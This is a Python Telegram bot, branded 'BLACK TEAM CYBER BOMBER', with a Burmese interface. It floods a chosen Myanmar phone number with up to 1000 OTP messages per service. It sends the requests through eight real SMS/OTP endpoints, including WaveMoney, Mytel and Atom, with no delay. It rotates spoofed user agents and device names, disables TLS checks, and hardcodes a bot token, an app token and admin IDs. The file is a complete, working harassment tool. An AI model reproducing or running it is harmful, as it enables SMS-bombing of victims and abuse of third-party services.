#!/usr/bin/env python3
"""
BLACK TEAM - CYBER BOMBER (မြန်မာဘာသာ) | NO DELAY | NEW APIs
"""

import logging
import requests
import threading
import random
import json
import os
from datetime import datetime
from typing import Dict, List, Set
from collections import defaultdict

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, MessageHandler, filters,
    CallbackQueryHandler, ConversationHandler, CallbackContext
)

# ==================== ရိုးရှင်းသော Banner ====================
BANNER = """
┌─────────────────────────────────────────────────────────────┐
│          🔥 BLACK TEAM CYBER BOMBER (NO DELAY) 🔥           │
│  🌊 WAVE  📱 MYTEL  📡 ATOM  🟣 MAHAR  🟤 TAY  📘 SAYA      │
│              🎬 SHWE  🎮 AKH      (API 8 ခု)                │
└─────────────────────────────────────────────────────────────┘
"""

# ==================== CONFIGURATION ====================
TELEGRAM_BOT_TOKEN = "8749789047:AAGEVtnYZRoynLLiq2_7KSxKnQvDUNJZmQQ"
MASTER_ADMINS = {8735813086 , 8007411901 }

AUTH_FILE = "authorized_users.json"

def load_authorized_users() -> Set[int]:
    if os.path.exists(AUTH_FILE):
        try:
            with open(AUTH_FILE, 'r') as f:
                data = json.load(f)
                return set(data.get('users', []))
        except:
            pass
    return set()

def save_authorized_users(users: Set[int]):
    with open(AUTH_FILE, 'w') as f:
        json.dump({'users': list(users)}, f)

AUTHORIZED_USERS = load_authorized_users()
AUTHORIZED_USERS.update(MASTER_ADMINS)
save_authorized_users(AUTHORIZED_USERS)

# ==================== API ENDPOINTS ====================
# မူလ API များ
WAVEMONEY_API = "https://api.wavemoney.io:8100/v3/wmt-mfs-otp/generate-otp"
MYTEL_API = "https://apis.mytel.com.mm/myid/authen/v1.0/login/method/otp/get-otp"
ATOM_API = "https://store.atom.com.mm/mytmapi/v1/my/local-auth/send-otp"
MAHAR_URL = "https://api.maharprod.com/sms/v1/movie/telenor/atom_sms"
MAHAR_HEADERS = {
    "user-agent": "Dart/3.9 (dart:io)",
    "content-type": "application/json",
    "accept-encoding": "gzip",
    "host": "api.maharprod.com"
}

# ---------- API အသစ်များ ----------
# 1. Taythanthar
TAYTHANTHAR_URL = "https://asia-southeast1-eb-ttt-prod-fbb6a.cloudfunctions.net/API5/users/login"
TAYTHANTHAR_HEADERS = {
    "Host": "asia-southeast1-eb-ttt-prod-fbb6a.cloudfunctions.net",
    "Connection": "keep-alive",
    "sec-ch-ua-platform": "\"Android\"",
    "sec-ch-ua": "\"Not(A:Brand\";v=\"8\", \"Chromium\";v=\"144\", \"Google Chrome\";v=\"144\"",
    "sec-ch-ua-mobile": "?1",
    "Device": "null",
    "Save-Data": "on",
    "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Mobile Safari/537.36",
    "Content-Type": "text/plain;charset=UTF-8",
    "Token": "undefined",
    "Accept": "*/*",
    "Origin": "https://www.taythanthar.com",
    "Sec-Fetch-Site": "cross-site",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Dest": "empty",
    "Referer": "https://www.taythanthar.com/",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Accept-Language": "en-US,en;q=0.9"
}

# 2. Saya Education
SAYA_URL = "https://backend.saya.education/api/login"
SAYA_HEADERS = {
    "Host": "backend.saya.education",
    "Connection": "keep-alive",
    "sec-ch-ua-platform": "\"Android\"",
    "sec-ch-ua": "\"Not(A:Brand\";v=\"8\", \"Chromium\";v=\"144\", \"Google Chrome\";v=\"144\"",
    "sec-ch-ua-mobile": "?1",
    "Save-Data": "on",
    "app-version": "V1",
    "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Mobile Safari/537.36",
    "Accept": "application/json, text/plain, */*",
    "Content-Type": "application/json",
    "app_token": "233969ab38d6bcde2c76a0fb37a2ff084c91e4f68dd45a484f4e083909d09cf2",
    "platform": "web",
    "Origin": "https://www.saya.education",
    "Sec-Fetch-Site": "same-site",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Dest": "empty",
    "Referer": "https://www.saya.education/",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Accept-Language": "en-US,en;q=0.9"
}

# 3. ShweStream
SHWESTREAM_URL = "https://api.shwestream.com/api/v1/auth/send-otp"
SHWESTREAM_HEADERS = {
    "Host": "api.shwestream.com",
    "Connection": "keep-alive",
    "sec-ch-ua-platform": "\"Android\"",
    "sec-ch-ua": "\"Not(A:Brand\";v=\"8\", \"Chromium\";v=\"144\", \"Google Chrome\";v=\"144\"",
    "sec-ch-ua-mobile": "?1",
    "Save-Data": "on",
    "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Mobile Safari/537.36",
    "Accept": "application/json",
    "Content-Type": "application/json",
    "skipAuth": "true",
    "Origin": "https://web.shwestream.com",
    "Sec-Fetch-Site": "same-site",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Dest": "empty",
    "Referer": "https://web.shwestream.com/",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Accept-Language": "en-US,en;q=0.9"
}

# 4. AKH Game Shop
AKH_URL = "https://akhgameshop.org/api/send-phone-otp"
AKH_HEADERS = {
    "Host": "akhgameshop.org",
    "Connection": "keep-alive",
    "sec-ch-ua-platform": "\"Android\"",
    "Save-Data": "on",
    "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Mobile Safari/537.36",
    "Accept": "application/json",
    "sec-ch-ua": "\"Not(A:Brand\";v=\"8\", \"Chromium\";v=\"144\", \"Google Chrome\";v=\"144\"",
    "Content-Type": "application/json",
    "sec-ch-ua-mobile": "?1",
    "Origin": "https://akhgameshop.com",
    "Sec-Fetch-Site": "cross-site",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Dest": "empty",
    "Referer": "https://akhgameshop.com/",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Accept-Language": "en-US,en;q=0.9"
}

# Atom User-Agents (မူလ)
ATOM_UA_LIST = [
    "MyTM/4.13.0/Android/30", "MyTM/4.12.0/Android/29", "MyTM/4.11.0/Android/28",
    "MyTM/4.10.0/Android/27", "MyTM/4.9.0/Android/26", "MyTM/4.8.0/Android/25",
]
ATOM_DEVICE_LIST = [
    "Xiaomi Redmi Note 8 Pro", "Samsung Galaxy A52", "OPPO Reno5",
    "Xiaomi Redmi Note 9 Pro", "Realme 7 Pro", "POCO X3 Pro"
]

# Conversation States
AWAITING_PHONE, AWAITING_COUNT = range(2)
AWAITING_ADD_USER, AWAITING_REMOVE_USER = range(2)

active_attacks: Dict[int, 'AttackSession'] = {}
user_stats: Dict[int, Dict] = defaultdict(lambda: {"total": 0, "success": 0, "failed": 0})

logging.basicConfig(format='%(asctime)s - %(name)s - %(levelname)s - %(message)s', level=logging.INFO)
logger = logging.getLogger(__name__)

# ==================== Attack Session ====================
class AttackSession:
    def __init__(self, user_id: int, phone: str, count: int, selected_apis: List[str]):
        self.user_id = user_id
        self.phone = phone
        self.total_count = count * len(selected_apis)
        self.current_count = 0
        self.success_count = 0
        self.failed_count = 0
        self.is_active = True
        self.start_time = datetime.now()
        self.message_id = None
        self.chat_id = None
        self.selected_apis = selected_apis

# ==================== Access Control ====================
def is_master_admin(user_id: int) -> bool:
    return user_id in MASTER_ADMINS

def is_authorized(user_id: int) -> bool:
    return user_id in AUTHORIZED_USERS

def add_user(user_id: int) -> bool:
    if user_id not in AUTHORIZED_USERS:
        AUTHORIZED_USERS.add(user_id)
        save_authorized_users(AUTHORIZED_USERS)
        return True
    return False

def remove_user(user_id: int) -> bool:
    if user_id in AUTHORIZED_USERS and user_id not in MASTER_ADMINS:
        AUTHORIZED_USERS.remove(user_id)
        save_authorized_users(AUTHORIZED_USERS)
        return True
    return False

def get_user_count() -> int:
    return len(AUTHORIZED_USERS)

def get_user_list_text() -> str:
    users_list = list(AUTHORIZED_USERS)
    master_count = sum(1 for uid in users_list if uid in MASTER_ADMINS)
    normal_count = len(users_list) - master_count
    
    lines = []
    lines.append(f"📊 **စုစုပေါင်းအသုံးပြုသူ:** {len(users_list)}")
    lines.append(f"👑 **မာစတာအက်ဒမင်:** {master_count}")
    lines.append(f"👤 **သာမန်အသုံးပြုသူ:** {normal_count}")
    lines.append("")
    lines.append("📋 **အသုံးပြုသူစာရင်း:**")
    lines.append("")
    
    for uid in users_list:
        if uid in MASTER_ADMINS:
            lines.append(f"  👑 `{uid}` (မာစတာအက်ဒမင်)")
        else:
            lines.append(f"  👤 `{uid}`")
    
    return "\n".join(lines)

# ==================== Menus (မြန်မာလို) ====================
def get_main_menu(user_id: int) -> InlineKeyboardMarkup:
    keyboard = [
        [InlineKeyboardButton("💣 တိုက်ခိုက်မှုစတင်ရန်", callback_data="menu_attack")],
        [InlineKeyboardButton("📊 ကျွန်ုပ်၏စာရင်းအင်း", callback_data="menu_stats"),
         InlineKeyboardButton("🛑 ရပ်ရန်", callback_data="menu_stop")],
    ]
    if is_master_admin(user_id):
        keyboard.append([InlineKeyboardButton("👑 အက်ဒမင်အကန်း", callback_data="menu_admin")])
    return InlineKeyboardMarkup(keyboard)

def get_admin_menu() -> InlineKeyboardMarkup:
    keyboard = [
        [InlineKeyboardButton("➕ အသုံးပြုသူထည့်ရန်", callback_data="admin_add"),
         InlineKeyboardButton("➖ အသုံးပြုသူဖျက်ရန်", callback_data="admin_remove")],
        [InlineKeyboardButton("📋 အသုံးပြုသူစာရင်း", callback_data="admin_list")],
        [InlineKeyboardButton("◀️ နောက်သို့", callback_data="menu_main")]
    ]
    return InlineKeyboardMarkup(keyboard)

def get_api_selection_menu(phone: str) -> InlineKeyboardMarkup:
    keyboard = [
        [InlineKeyboardButton("🌊 WAVE", callback_data="api_wave"),
         InlineKeyboardButton("📱 MYTEL", callback_data="api_mytel")],
        [InlineKeyboardButton("📡 ATOM", callback_data="api_atom"),
         InlineKeyboardButton("🟣 MAHAR", callback_data="api_mahar")],
        [InlineKeyboardButton("🟤 TAYTHANTHAR", callback_data="api_tay")],
        [InlineKeyboardButton("📘 SAYA", callback_data="api_saya"),
         InlineKeyboardButton("🎬 SHWESTREAM", callback_data="api_shwe")],
        [InlineKeyboardButton("🎮 AKH GAME SHOP", callback_data="api_akh")],
        [InlineKeyboardButton("🔥 အားလုံး (8x အမြန်)", callback_data="api_all")],
        [InlineKeyboardButton("◀️ နောက်သို့", callback_data="menu_main")]
    ]
    return InlineKeyboardMarkup(keyboard)

# ==================== API Functions ====================
def send_wavemoney_request(phone: str) -> bool:
    try:
        res = requests.get(f"{WAVEMONEY_API}?msisdn={phone}", timeout=3)
        return res.status_code == 200
    except:
        return False

def send_mytel_request(phone: str) -> bool:
    try:
        p = "959" + phone[2:] if phone.startswith('09') else phone
        res = requests.get(f"{MYTEL_API}?phoneNumber={p}", timeout=3)
        return res.status_code == 200
    except:
        return False

def send_atom_request(phone: str) -> bool:
    try:
        headers = {
            "user-agent": random.choice(ATOM_UA_LIST),
            "device-name": random.choice(ATOM_DEVICE_LIST),
            "x-server-select": "production",
            "content-type": "application/json",
            "host": "store.atom.com.mm"
        }
        url = f"{ATOM_API}?msisdn={phone}&userid=-1&v=4.13.0"
        body = {"msisdn": phone}
        r = requests.post(url, headers=headers, json=body, timeout=3, verify=False)
        return r.status_code == 200
    except:
        return False

def send_mahar_request(phone: str) -> bool:
    try:
        if phone.startswith("09"):
            mahar_phone = "959" + phone[2:]
        else:
            mahar_phone = phone
        payload = {"phoneNumber": mahar_phone}
        r = requests.post(MAHAR_URL, headers=MAHAR_HEADERS, json=payload, timeout=5, verify=False)
        return r.status_code == 200
    except:
        return False

# ----- API အသစ်များ -----
def send_taythanthar_request(phone: str) -> bool:
    try:
        if phone.startswith("09"):
            tay_phone = "+959" + phone[2:]
        else:
            tay_phone = phone
        data = f'{{"phone_number":"{tay_phone}"}}'
        r = requests.post(TAYTHANTHAR_URL, headers=TAYTHANTHAR_HEADERS, data=data, timeout=5, verify=False)
        return r.status_code == 200
    except:
        return False

def send_saya_request(phone: str) -> bool:
    try:
        if phone.startswith("09"):
            saya_phone = int("959" + phone[2:])
        else:
            saya_phone = int(phone)
        data = f'{{"phone":{saya_phone},"g-recaptcha-response":"","platform":1}}'
        r = requests.post(SAYA_URL, headers=SAYA_HEADERS, data=data, timeout=5, verify=False)
        return r.status_code == 200
    except:
        return False

def send_shwestream_request(phone: str) -> bool:
    try:
        if phone.startswith("09"):
            shwe_phone = "959" + phone[2:]
        else:
            shwe_phone = phone
        data = f'{{"phone":"{shwe_phone}"}}'
        r = requests.post(SHWESTREAM_URL, headers=SHWESTREAM_HEADERS, data=data, timeout=5, verify=False)
        return r.status_code == 200
    except:
        return False

def send_akh_request(phone: str) -> bool:
    try:
        # AKH uses 09XXXXXXXXX directly
        data = f'{{"phone":"{phone}"}}'
        r = requests.post(AKH_URL, headers=AKH_HEADERS, data=data, timeout=5, verify=False)
        return r.status_code == 200
    except:
        return False

# API Registry
API_FUNCS = {
    "wave": send_wavemoney_request,
    "mytel": send_mytel_request,
    "atom": send_atom_request,
    "mahar": send_mahar_request,
    "tay": send_taythanthar_request,
    "saya": send_saya_request,
    "shwe": send_shwestream_request,
    "akh": send_akh_request,
}
API_NAMES = {
    "wave": "🌊 WAVE",
    "mytel": "📱 MYTEL",
    "atom": "📡 ATOM",
    "mahar": "🟣 MAHAR",
    "tay": "🟤 TAYTHANTHAR",
    "saya": "📘 SAYA",
    "shwe": "🎬 SHWESTREAM",
    "akh": "🎮 AKH",
}

# ==================== Telegram Handlers (မြန်မာလို) ====================
async def start(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    user_name = update.effective_user.first_name
    
    if not is_authorized(user_id):
        await update.message.reply_text(
            f"❌ **ဝင်ခွင့်ငြင်းပယ်ခြင်း**\n\nသင်၏ ID: `{user_id}`\nအကူအညီအတွက် @studyer882 ကိုဆက်သွယ်ပါ။",
            parse_mode='Markdown'
        )
        return
    
    stats = user_stats[user_id]
    role = "👑 မာစတာအက်ဒမင်" if is_master_admin(user_id) else "⚡ အသုံးပြုသူ"
    
    text = f"""
{BANNER}

┌─────────────────────────────────────┐
│ 👤 အသုံးပြုသူ    : {user_name}
│ 🆔 ID          : `{user_id}`
│ 👑 အဆင့်        : {role}
│ 📊 စုစုပေါင်း   : {stats['total']}
│ ✅ အောင်မြင်     : {stats['success']}
│ ⚠️ ကျရှုံး       : {stats['failed']}
└─────────────────────────────────────┘

⚡ အမြန်နှုန်းမုဒ် (NO DELAY) အသက်ဝင်နေပါသည်။
🔥 အောက်ပါရွေးချယ်မှုတစ်ခုကို ရွေးပါ။
"""
    await update.message.reply_text(text, parse_mode='Markdown', reply_markup=get_main_menu(user_id))

async def menu_callback(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    user_id = update.effective_user.id
    data = query.data
    
    if not is_authorized(user_id):
        await query.edit_message_text("❌ ဝင်ခွင့်မရှိပါ။")
        return
    
    if data == "menu_main":
        await query.edit_message_text(f"{BANNER}\n\n⚡ အသင့်ရှိပါသည်။", reply_markup=get_main_menu(user_id))
    
    elif data == "menu_attack":
        await query.edit_message_text(
            "📱 **ပစ်မှတ်ဖုန်းနံပါတ်ထည့်ပါ**\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "📌 ပုံစံ: `09XXXXXXXXX`\n"
            "📌 ဥပမာ: `09123456789`\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "📝 နံပါတ်ရိုက်ထည့်ပါ။",
            parse_mode='Markdown'
        )
        return AWAITING_PHONE
    
    elif data == "menu_stats":
        stats = user_stats[user_id]
        active = "🔴 လုပ်ဆောင်နေသည်" if user_id in active_attacks else "🟢 အနားယူနေသည်"
        rate = (stats['success']/stats['total']*100 if stats['total']>0 else 0)
        text = f"""
📊 **သင်၏စာရင်းအင်း**

━━━━━━━━━━━━━━━━━━━━
👤 ID      : `{user_id}`
🎯 အခြေအနေ : {active}
💣 စုစုပေါင်း : {stats['total']}
✅ အောင်မြင် : {stats['success']}
⚠️ ကျရှုံး   : {stats['failed']}
📈 အောင်မြင်နှုန်း : {rate:.1f}%
━━━━━━━━━━━━━━━━━━━━

⚡ အမြန်နှုန်းမုဒ်
"""
        await query.edit_message_text(text, parse_mode='Markdown', reply_markup=get_main_menu(user_id))
    
    elif data == "menu_stop":
        if user_id in active_attacks:
            active_attacks[user_id].is_active = False
            await query.edit_message_text("🛑 **တိုက်ခိုက်မှုရပ်တန့်ခဲ့သည်။**", parse_mode='Markdown', reply_markup=get_main_menu(user_id))
        else:
            await query.edit_message_text("❌ **လုပ်ဆောင်နေသောတိုက်ခိုက်မှုမရှိပါ။**", parse_mode='Markdown', reply_markup=get_main_menu(user_id))
    
    elif data == "menu_admin" and is_master_admin(user_id):
        text = f"""
👑 **အက်ဒမင်အကန်း**

━━━━━━━━━━━━━━━━━━━━
📊 စုစုပေါင်းအသုံးပြုသူ: {get_user_count()}
👥 မာစတာအက်ဒမင်: {len(MASTER_ADMINS)}
━━━━━━━━━━━━━━━━━━━━

အောက်ပါရွေးချယ်မှုတစ်ခုကိုရွေးပါ။
"""
        await query.edit_message_text(text, parse_mode='Markdown', reply_markup=get_admin_menu())
    
    elif data == "admin_add" and is_master_admin(user_id):
        await query.edit_message_text(
            "➕ **အသုံးပြုသူထည့်ရန်**\n\nထည့်လိုသော User ID ကိုပို့ပါ။\nဥပမာ: `123456789`\n\nID ရိုက်ထည့်ပါ။",
            parse_mode='Markdown'
        )
        return AWAITING_ADD_USER
    
    elif data == "admin_remove" and is_master_admin(user_id):
        await query.edit_message_text(
            "➖ **အသုံးပြုသူဖျက်ရန်**\n\nဖျက်လိုသော User ID ကိုပို့ပါ။\nဥပမာ: `123456789`\n\nID ရိုက်ထည့်ပါ။",
            parse_mode='Markdown'
        )
        return AWAITING_REMOVE_USER
    
    elif data == "admin_list" and is_master_admin(user_id):
        user_list_text = get_user_list_text()
        await query.edit_message_text(
            f"📋 **အသုံးပြုသူစာရင်း**\n\n{user_list_text}",
            parse_mode='Markdown',
            reply_markup=get_admin_menu()
        )

async def handle_phone_input(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_authorized(user_id):
        await update.message.reply_text("❌ ဝင်ခွင့်မရှိပါ။")
        return ConversationHandler.END
    
    phone = update.message.text.strip()
    if not phone.startswith("09") or len(phone) != 11 or not phone.isdigit():
        await update.message.reply_text("❌ ပုံစံမမှန်ပါ။ 09XXXXXXXXX ပုံစံသုံးပါ။")
        return AWAITING_PHONE
    
    context.user_data['target_phone'] = phone
    await update.message.reply_text(
        f"🎯 **ပစ်မှတ်:** `{phone}`\n\n📡 **API ရွေးချယ်ပါ။**",
        parse_mode='Markdown',
        reply_markup=get_api_selection_menu(phone)
    )
    return AWAITING_COUNT

async def api_callback(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await query.edit_message_text("❌ ဝင်ခွင့်မရှိပါ။")
        return ConversationHandler.END
    
    data = query.data
    phone = context.user_data.get('target_phone', '')
    
    if data == "api_wave":
        apis = ["wave"]
    elif data == "api_mytel":
        apis = ["mytel"]
    elif data == "api_atom":
        apis = ["atom"]
    elif data == "api_mahar":
        apis = ["mahar"]
    elif data == "api_tay":
        apis = ["tay"]
    elif data == "api_saya":
        apis = ["saya"]
    elif data == "api_shwe":
        apis = ["shwe"]
    elif data == "api_akh":
        apis = ["akh"]
    elif data == "api_all":
        apis = ["wave", "mytel", "atom", "mahar", "tay", "saya", "shwe", "akh"]
    else:
        return ConversationHandler.END
    
    context.user_data['apis'] = apis
    api_names = ", ".join([API_NAMES[a] for a in apis])
    
    await query.edit_message_text(
        f"🔢 **အကြိမ်အရေအတွက်ထည့်ပါ**\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 ပစ်မှတ်: `{phone}`\n"
        f"📡 API များ: {api_names}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"⚡ အများဆုံး: 1000 | အမြန်နှုန်း (NO DELAY)\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"📝 အကြိမ်ရေရိုက်ထည့်ပါ။",
        parse_mode='Markdown'
    )
    return AWAITING_COUNT

async def handle_count_input(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_authorized(user_id):
        await update.message.reply_text("❌ ဝင်ခွင့်မရှိပါ။")
        return ConversationHandler.END
    
    try:
        count = int(update.message.text.strip())
        if count < 1 or count > 1000:
            raise ValueError
    except:
        await update.message.reply_text("❌ ဂဏန်းမမှန်ပါ။ 1 မှ 1000 အတွင်းထည့်ပါ။")
        return AWAITING_COUNT
    
    phone = context.user_data['target_phone']
    apis = context.user_data['apis']
    
    if user_id in active_attacks:
        await update.message.reply_text("❌ တိုက်ခိုက်မှုတစ်ခုလုပ်ဆောင်နေပါသည်။ /stop သုံးပါ။")
        return ConversationHandler.END
    
    session = AttackSession(user_id, phone, count, apis)
    session.chat_id = update.message.chat_id
    
    api_names = ", ".join([API_NAMES[a] for a in apis])
    msg = await update.message.reply_text(
        f"⚔️ **တိုက်ခိုက်မှုစတင်ပြီ**\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 ပစ်မှတ်: `{phone}`\n"
        f"📡 API များ: {api_names}\n"
        f"🔢 စုစုပေါင်း: {session.total_count}\n"
        f"⚡ အမြန်နှုန်း: NO DELAY\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"🔥 တိုက်ခိုက်နေသည်...",
        parse_mode='Markdown'
    )
    session.message_id = msg.message_id
    active_attacks[user_id] = session
    threading.Thread(target=attack_worker, args=(session,), daemon=True).start()
    return ConversationHandler.END

def attack_worker(session: AttackSession):
    import asyncio
    from telegram import Bot
    
    while session.is_active and session.current_count < session.total_count:
        for api in session.selected_apis:
            if not session.is_active:
                break
            try:
                success = API_FUNCS[api](session.phone)
                if success:
                    session.success_count += 1
                else:
                    session.failed_count += 1
            except:
                session.failed_count += 1
            session.current_count += 1
    
    user_stats[session.user_id]['total'] += session.total_count
    user_stats[session.user_id]['success'] += session.success_count
    user_stats[session.user_id]['failed'] += session.failed_count
    
    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        bot = Bot(TELEGRAM_BOT_TOKEN)
        
        rate = (session.success_count/session.total_count*100 if session.total_count > 0 else 0)
        result_text = f"""
✅ **တိုက်ခိုက်မှုပြီးဆုံးပါပြီ**

━━━━━━━━━━━━━━━━━━━━
🎯 ပစ်မှတ်: `{session.phone}`
📡 API များ: {', '.join([API_NAMES[a] for a in session.selected_apis])}
✅ အောင်မြင်: {session.success_count}
⚠️ ကျရှုံး (Rate Limit): {session.failed_count}
📈 အောင်မြင်နှုန်း: {rate:.1f}%
━━━━━━━━━━━━━━━━━━━━

🔥 BLACK TEAM | အမြန်နှုန်းမုဒ်
"""
        loop.run_until_complete(bot.delete_message(session.chat_id, session.message_id))
        loop.run_until_complete(bot.send_message(session.chat_id, result_text, parse_mode='Markdown', reply_markup=get_main_menu(session.user_id)))
    except:
        pass
    
    if session.user_id in active_attacks:
        del active_attacks[session.user_id]

async def handle_add_user(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_master_admin(user_id):
        await update.message.reply_text("❌ မာစတာအက်ဒမင်များသာ ထည့်နိုင်သည်။")
        return ConversationHandler.END
    
    try:
        new_id = int(update.message.text.strip())
        if add_user(new_id):
            await update.message.reply_text(f"✅ အသုံးပြုသူ `{new_id}` ကိုထည့်သွင်းပြီးပါပြီ။", parse_mode='Markdown', reply_markup=get_admin_menu())
        else:
            await update.message.reply_text(f"⚠️ အသုံးပြုသူ `{new_id}` ရှိနှင့်ပြီးသားဖြစ်သည်။", parse_mode='Markdown', reply_markup=get_admin_menu())
    except:
        await update.message.reply_text("❌ ID မမှန်ကန်ပါ။", reply_markup=get_admin_menu())
    
    return ConversationHandler.END

async def handle_remove_user(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_master_admin(user_id):
        await update.message.reply_text("❌ မာစတာအက်ဒမင်များသာ ဖျက်နိုင်သည်။")
        return ConversationHandler.END
    
    try:
        remove_id = int(update.message.text.strip())
        if remove_id in MASTER_ADMINS:
            await update.message.reply_text("❌ မာစတာအက်ဒမင်ကို မဖျက်နိုင်ပါ။", reply_markup=get_admin_menu())
        elif remove_user(remove_id):
            await update.message.reply_text(f"✅ အသုံးပြုသူ `{remove_id}` ကိုဖျက်ပစ်လိုက်ပါပြီ။", parse_mode='Markdown', reply_markup=get_admin_menu())
        else:
            await update.message.reply_text(f"⚠️ အသုံးပြုသူ `{remove_id}` မတွေ့ရပါ။", parse_mode='Markdown', reply_markup=get_admin_menu())
    except:
        await update.message.reply_text("❌ ID မမှန်ကန်ပါ။", reply_markup=get_admin_menu())
    
    return ConversationHandler.END

async def stop_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id in active_attacks:
        active_attacks[user_id].is_active = False
        await update.message.reply_text("🛑 တိုက်ခိုက်မှုရပ်တန့်သွားပါပြီ။", reply_markup=get_main_menu(user_id))
    else:
        await update.message.reply_text("❌ လုပ်ဆောင်နေသောတိုက်ခိုက်မှုမရှိပါ။", reply_markup=get_main_menu(user_id))

# ==================== MAIN ====================
def main():
    print(BANNER)
    print(f"🔥 BLACK TEAM v8.0 (မြန်မာဘာသာ) | အသုံးပြုသူ: {get_user_count()}")
    
    app = Application.builder().token(TELEGRAM_BOT_TOKEN).build()
    
    # Attack conversation
    attack_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(menu_callback, pattern="^menu_attack$")],
        states={
            AWAITING_PHONE: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_phone_input)],
            AWAITING_COUNT: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_count_input),
                CallbackQueryHandler(api_callback, pattern="^api_")
            ],
        },
        fallbacks=[CommandHandler("stop", stop_command)],
    )
    
    # Add user conversation
    add_user_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(menu_callback, pattern="^admin_add$")],
        states={AWAITING_ADD_USER: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_add_user)]},
        fallbacks=[CommandHandler("start", start)],
    )
    
    # Remove user conversation
    remove_user_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(menu_callback, pattern="^admin_remove$")],
        states={AWAITING_REMOVE_USER: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_remove_user)]},
        fallbacks=[CommandHandler("start", start)],
    )
    
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("stop", stop_command))
    app.add_handler(attack_conv)
    app.add_handler(add_user_conv)
    app.add_handler(remove_user_conv)
    app.add_handler(CallbackQueryHandler(menu_callback, pattern="^menu_"))
    app.add_handler(CallbackQueryHandler(api_callback, pattern="^api_"))
    
    print("🤖 BOT စတင်အလုပ်လုပ်နေပါပြီ...")
    app.run_polling()

if __name__ == "__main__":
    main()
